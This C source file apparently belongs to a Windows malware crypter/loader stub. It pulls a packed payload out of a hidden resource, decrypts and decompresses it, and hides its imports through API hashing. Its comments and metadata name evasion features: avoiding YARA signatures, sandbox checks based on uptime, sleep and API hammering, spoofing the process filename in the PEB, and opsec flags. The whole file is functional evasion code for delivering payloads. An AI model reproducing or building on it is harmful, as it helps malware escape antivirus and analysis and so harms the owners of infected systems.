#include "Payload.h"
#include "Common.h"
#include "ApiHashing.h"
#include "..\Engine\PeBuilder.h"
#include "..\Engine\EntropyCodec.h"
#include "..\Engine\Xtea.h"

typedef HRSRC   (WINAPI *pfnFindResourceW)(HMODULE, LPCWSTR, LPCWSTR);
typedef HGLOBAL (WINAPI *pfnLoadResource)(HMODULE, HRSRC);
typedef LPVOID  (WINAPI *pfnLockResource)(HGLOBAL);
typedef DWORD   (WINAPI *pfnSizeofResource)(HMODULE, HRSRC);
typedef LPVOID  (WINAPI *pfnVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL    (WINAPI *pfnVirtualFree)(LPVOID, SIZE_T, DWORD);
typedef BOOL    (WINAPI *pfnEnumResourceNamesW)(HMODULE, LPCWSTR, ENUMRESNAMEPROCW, LONG_PTR);

#define RESOLVE_API(TYPE, HMOD, HASH) ((TYPE)GetProcAddressH(HMOD, HASH))

/* The output carries exactly one RT_RCDATA entry (CloneMeta never copies donor
 * RCDATA), so the payload is found by enumeration — no per-build ID constant and
 * no build-time marker patch in the stub image. */
static BOOL CALLBACK EnumRcDataId(HMODULE hModule, LPCWSTR lpType, LPWSTR lpName, LONG_PTR lParam)
{
    (void)hModule; (void)lpType;
    if (HIWORD(lpName) == 0) { *(WORD*)lParam = LOWORD(lpName); return FALSE; }
    return TRUE;
}

/* GetPayloadFromResource
 *
 * Parses the 280-byte PAYLOAD_METADATA block appended after the entropy-shaped
 * (EntropyCodec) XTEA blob in the .rsrc section (RT_RCDATA, found by
 * enumeration — the stub has no resource-ID constant or build-time marker).
 *
 * blobSize in metadata is the DECODED XTEA blob size; the resource physically
 * holds blobSize*2 encoded bytes immediately before the metadata block.
 *
 * Metadata block layout (offsets from magic position p, growing toward lower addresses):
 *
 *   p[  0..  3]  magic          = key_salt[0]^key_salt[1]^key_salt[2]^key_salt[3]
 *   p[  -4.. -1] flags          = OPSEC_FLAG_* + EVASION_FLAG_* bitmask
 *   p[  -8.. -5] hammer_ms      = API-hammer duration (ms); 0 = default 3000
 *   p[ -12.. -9] uptime_min     = uptime threshold (minutes); 0 = default 2
 *   p[ -16..-13] sleep_fwd_ms   = sleep-fwd duration (ms); 0 = default 500
 *   p[ -48..-17] semaphore_name = exec-ctrl semaphore (32 bytes)
 *   p[-112..-49] spoof_exe      = PEB spoof filename (64 bytes)
 *   p[-240..-113] exportArg     = export argument string (128 bytes)
 *   p[-244..-241] exportHash    = per-build-seed Djb2 hash of DLL export; 0 = none
 *   p[-248..-245] blobSize      = DECODED XTEA blob size (encoded footprint = 2x)
 *   p[-252..-249] stubSize      = mutated ASM decryptor size
 *   p[-256..-253] origSize      = original decompressed PE size
 *   p[-260..-257] dll+pad       = [dll_idx0, dll_idx1, dll_idx2, 0x00]
 *   p[-276..-261] key_salt      = per-build XTEA key salt (16 bytes / 4 DWORDs)
 *   (= 280 bytes total; kMagicOffset = 276; blob starts immediately before key_salt)
 *
 * Verification: scan backwards from end of resource (up to 128 bytes to tolerate
 * UpdateResource alignment padding) looking for a DWORD equal to XOR of the
 * 4 DWORDs that make up key_salt.  No fixed magic constant — no static YARA anchor.
 */
BOOL GetPayloadFromResource(PBYTE*  ppRawPayload,
                             PDWORD  pdwPayloadSize,
                             PDWORD  pdwMutatedStubSize,
                             PDWORD  pdwOriginalDecompressedSize,
                             DWORD   key_salt[4],
                             BYTE    dll_indices[3],
                             DWORD*  pdwExportHash,
                             LPCSTR* ppExportArg,
                             LPCSTR* ppSpoofExe,
                             LPCSTR* ppSemaphoreName,
                             DWORD*  pdwSleepFwdMs,
                             DWORD*  pdwUptimeMin,
                             DWORD*  pdwHammerMs,
                             DWORD*  pdwOpsecFlags,
                             PDWORD  pdwError)
{
    HMODULE hKernel32 = GetModuleHandleH(g_Hash_kernel32);
    if (!hKernel32) { if (pdwError) *pdwError = 99; return FALSE; }

    pfnFindResourceW  pFindResourceW  = RESOLVE_API(pfnFindResourceW,  hKernel32, g_Hash_FindResourceW);
    pfnLoadResource   pLoadResource   = RESOLVE_API(pfnLoadResource,   hKernel32, g_Hash_LoadResource);
    pfnLockResource   pLockResource   = RESOLVE_API(pfnLockResource,   hKernel32, g_Hash_LockResource);
    pfnSizeofResource pSizeofResource = RESOLVE_API(pfnSizeofResource, hKernel32, g_Hash_SizeofResource);
    pfnVirtualAlloc   pVirtualAlloc   = RESOLVE_API(pfnVirtualAlloc,   hKernel32, g_Hash_VirtualAlloc);

    if (!pFindResourceW)  { if (pdwError) *pdwError = 90; return FALSE; }
    if (!pLoadResource)   { if (pdwError) *pdwError = 91; return FALSE; }
    if (!pLockResource)   { if (pdwError) *pdwError = 92; return FALSE; }
    if (!pSizeofResource) { if (pdwError) *pdwError = 93; return FALSE; }
    if (!pVirtualAlloc)   { if (pdwError) *pdwError = 94; return FALSE; }

    /* Step 1: Locate and lock the single RT_RCDATA entry (the payload). */
    pfnEnumResourceNamesW pEnumResourceNames =
        RESOLVE_API(pfnEnumResourceNamesW, hKernel32, g_Hash_EnumResourceNamesW);
    if (!pEnumResourceNames) { if (pdwError) *pdwError = 95; return FALSE; }

    WORD resId = 0;
    pEnumResourceNames(NULL, (LPCWSTR)10 /* RT_RCDATA */, EnumRcDataId, (LONG_PTR)&resId);
    if (!resId) { if (pdwError) *pdwError = 100; return FALSE; }

    HRSRC hRes = pFindResourceW(NULL, MAKEINTRESOURCEW(resId), (LPCWSTR)10 /* RT_RCDATA */);
    if (!hRes) { if (pdwError) *pdwError = 100; return FALSE; }

    HGLOBAL hGlob    = pLoadResource(NULL, hRes);
    if (!hGlob) { if (pdwError) *pdwError = 101; return FALSE; }

    BYTE*   fileBuffer = (BYTE*)pLockResource(hGlob);
    DWORD   fileSize   = pSizeofResource(NULL, hRes);

    /* Minimum size: sizeof(PAYLOAD_METADATA) + 1 byte of blob */
    if (!fileBuffer || fileSize < (DWORD)(sizeof(PAYLOAD_METADATA) + 1)) {
        if (pdwError) *pdwError = 102;
        return FALSE;
    }

    /* Step 2: Find the metadata block by scanning backwards.
     *
     * UpdateResource may add up to ~64 bytes of alignment padding after our data,
     * so we scan up to 128 bytes from the end.  A candidate is valid when:
     *   magic == key_salt[0] ^ key_salt[1] ^ key_salt[2] ^ key_salt[3]
     * magic is the last field of PAYLOAD_METADATA, so key_salt sits
     * (sizeof(PAYLOAD_METADATA) - sizeof(DWORD)) = 276 bytes before magic.
     */
    static const DWORD kMagicOffset = sizeof(PAYLOAD_METADATA) - sizeof(DWORD);

    DWORD searchLimit = (fileSize > 128) ? 128 : fileSize;
    PBYTE pMagicFound = NULL;

    for (DWORD i = 0; i < searchLimit; i++) {
        BYTE* pMagicCandidate = fileBuffer + fileSize - 4 - i;

        /* Bounds check: need kMagicOffset more bytes before magic for the full struct */
        if ((DWORD)(pMagicCandidate - fileBuffer) < kMagicOffset) break;

        PAYLOAD_METADATA* pMetaCandidate = (PAYLOAD_METADATA*)(pMagicCandidate - kMagicOffset);
        DWORD candidateMagic = *(DWORD*)pMagicCandidate;
        DWORD expectedMagic  = pMetaCandidate->key_salt[0] ^ pMetaCandidate->key_salt[1]
                             ^ pMetaCandidate->key_salt[2] ^ pMetaCandidate->key_salt[3];

        if (candidateMagic == expectedMagic) {
            pMagicFound = pMagicCandidate;
            break;
        }
    }

    if (!pMagicFound) { if (pdwError) *pdwError = 103; return FALSE; }

    /* Step 3: Cast found position to PAYLOAD_METADATA and read all fields by name.
     * pMagicFound points to magic (last field); subtract kMagicOffset to reach struct start. */
    PAYLOAD_METADATA* pMeta = (PAYLOAD_METADATA*)(pMagicFound - kMagicOffset);

    /* The sensitive tail (exportArg..flags) is XTEA-encrypted and the resource view
     * is read-only, so decrypt a private copy and read every field from there.
     * Static storage: the strings handed to the caller must stay valid for the
     * whole process lifetime. */
    static PAYLOAD_METADATA s_meta;
    custom_memcpy(&s_meta, pMeta, sizeof(s_meta));
    Xtea_CryptMetadata((PBYTE)&s_meta + METADATA_ENC_OFFSET, METADATA_ENC_LENGTH, s_meta.key_salt);
    pMeta = &s_meta;

    DWORD  opsecFlags    = pMeta->flags;
    LPCSTR pSpoofExePtr  = pMeta->spoof_exe;
    LPCSTR pExportArgPtr = pMeta->exportArg;
    DWORD  exportHash    = pMeta->exportHash;
    DWORD  blobSize      = pMeta->blobSize;
    DWORD  stubSize      = pMeta->stubSize;
    DWORD  origSize      = pMeta->origSize;

    /* Sanity checks — encSize is the physical footprint of the blob in .rsrc.
     * The metadata block sits between the blob and the magic, so the encoded
     * blob must fit strictly before metaOffset - sizeof(PAYLOAD_METADATA).
     * blobSize is bounded below 2^31 so blobSize*2 cannot wrap. */
    if (blobSize == 0 || blobSize > 0x7FFFFFFFu) { if (pdwError) *pdwError = 104; return FALSE; }
    DWORD encSize = blobSize * 2;
    DWORD metaOffset = (DWORD)(pMagicFound - fileBuffer) + 4;
    if (metaOffset < (DWORD)sizeof(PAYLOAD_METADATA) ||
        encSize > metaOffset - (DWORD)sizeof(PAYLOAD_METADATA))
        { if (pdwError) *pdwError = 104; return FALSE; }
    if (stubSize == 0 || stubSize >= blobSize)    { if (pdwError) *pdwError = 105; return FALSE; }

    /* encoded blob starts immediately before the metadata block */
    DWORD blobStartOffset = metaOffset - (DWORD)sizeof(PAYLOAD_METADATA) - encSize;
    BYTE* rawBlob = fileBuffer + blobStartOffset;

    /* Step 4: Decode blob into a private RW allocation for in-place XTEA decryption */
    PBYTE pRetPayload = (PBYTE)pVirtualAlloc(NULL, blobSize,
                                              MEM_COMMIT | MEM_RESERVE,
                                              PAGE_READWRITE);
    if (!pRetPayload) { if (pdwError) *pdwError = 106; return FALSE; }

    /* Per-build alphabet: derived from the same key_salt the Builder used */
    BYTE entropyAlphabet[16];
    EntropyDeriveAlphabet((const BYTE*)pMeta->key_salt, entropyAlphabet);
    EntropyDecode(pRetPayload, rawBlob, blobSize, entropyAlphabet);

    /* Step 5: Return all metadata to caller */
    *ppRawPayload                = pRetPayload;
    *pdwPayloadSize              = blobSize;
    *pdwMutatedStubSize          = stubSize;
    *pdwOriginalDecompressedSize = origSize;

    key_salt[0] = pMeta->key_salt[0];
    key_salt[1] = pMeta->key_salt[1];
    key_salt[2] = pMeta->key_salt[2];
    key_salt[3] = pMeta->key_salt[3];

    dll_indices[0] = pMeta->dll_idx[0];
    dll_indices[1] = pMeta->dll_idx[1];
    dll_indices[2] = pMeta->dll_idx[2];

    /* exportHash, exportArg, spoofExe, semaphoreName — passed through to Stub.
     * Pointers point into s_meta (the static decrypted copy), valid for process lifetime. */
    if (pdwExportHash)   *pdwExportHash   = exportHash;
    if (ppExportArg)     *ppExportArg     = pExportArgPtr;
    if (ppSpoofExe)      *ppSpoofExe      = pSpoofExePtr;
    if (ppSemaphoreName) *ppSemaphoreName = pMeta->semaphore_name[0] ? pMeta->semaphore_name : NULL;
    if (pdwSleepFwdMs)   *pdwSleepFwdMs   = pMeta->sleep_fwd_ms;
    if (pdwUptimeMin)    *pdwUptimeMin    = pMeta->uptime_min;
    if (pdwHammerMs)     *pdwHammerMs     = pMeta->hammer_ms;
    if (pdwOpsecFlags)   *pdwOpsecFlags   = opsecFlags;

    return TRUE;
}

typedef LONG (NTAPI *pRtlDecompressBuffer_t)(USHORT, PUCHAR, ULONG, PUCHAR, ULONG, PULONG);

BOOL DecompressPayload(const BYTE* inBuffer, ULONG inSize, BYTE** outBuffer, ULONG outExpectedSize) {
    HMODULE hNtdll = GetModuleHandleH(g_Hash_ntdll);
    if (!hNtdll) return FALSE;

    pRtlDecompressBuffer_t pDecompress = RESOLVE_API(pRtlDecompressBuffer_t, hNtdll, g_Hash_RtlDecompressBuffer);
    if (!pDecompress) return FALSE;

    HMODULE hKernel32 = GetModuleHandleH(g_Hash_kernel32);
    pfnVirtualAlloc pVirtualAlloc = RESOLVE_API(pfnVirtualAlloc, hKernel32, g_Hash_VirtualAlloc);
    pfnVirtualFree pVirtualFree = RESOLVE_API(pfnVirtualFree, hKernel32, g_Hash_VirtualFree);

    if (!pVirtualAlloc || !pVirtualFree) return FALSE;

    *outBuffer = (BYTE*)pVirtualAlloc(NULL, outExpectedSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!*outBuffer) return FALSE;

    ULONG finalDecompressedSize = 0;
    LONG status = pDecompress(
        0x0002, /* COMPRESSION_FORMAT_LZNT1 */
        (PUCHAR)*outBuffer,
        outExpectedSize,
        (PUCHAR)inBuffer,
        inSize,
        &finalDecompressedSize
    );

    if (status != 0 || finalDecompressedSize != outExpectedSize) {
        pVirtualFree(*outBuffer, 0, MEM_RELEASE);
        *outBuffer = NULL;
        return FALSE;
    }

    return TRUE;
}
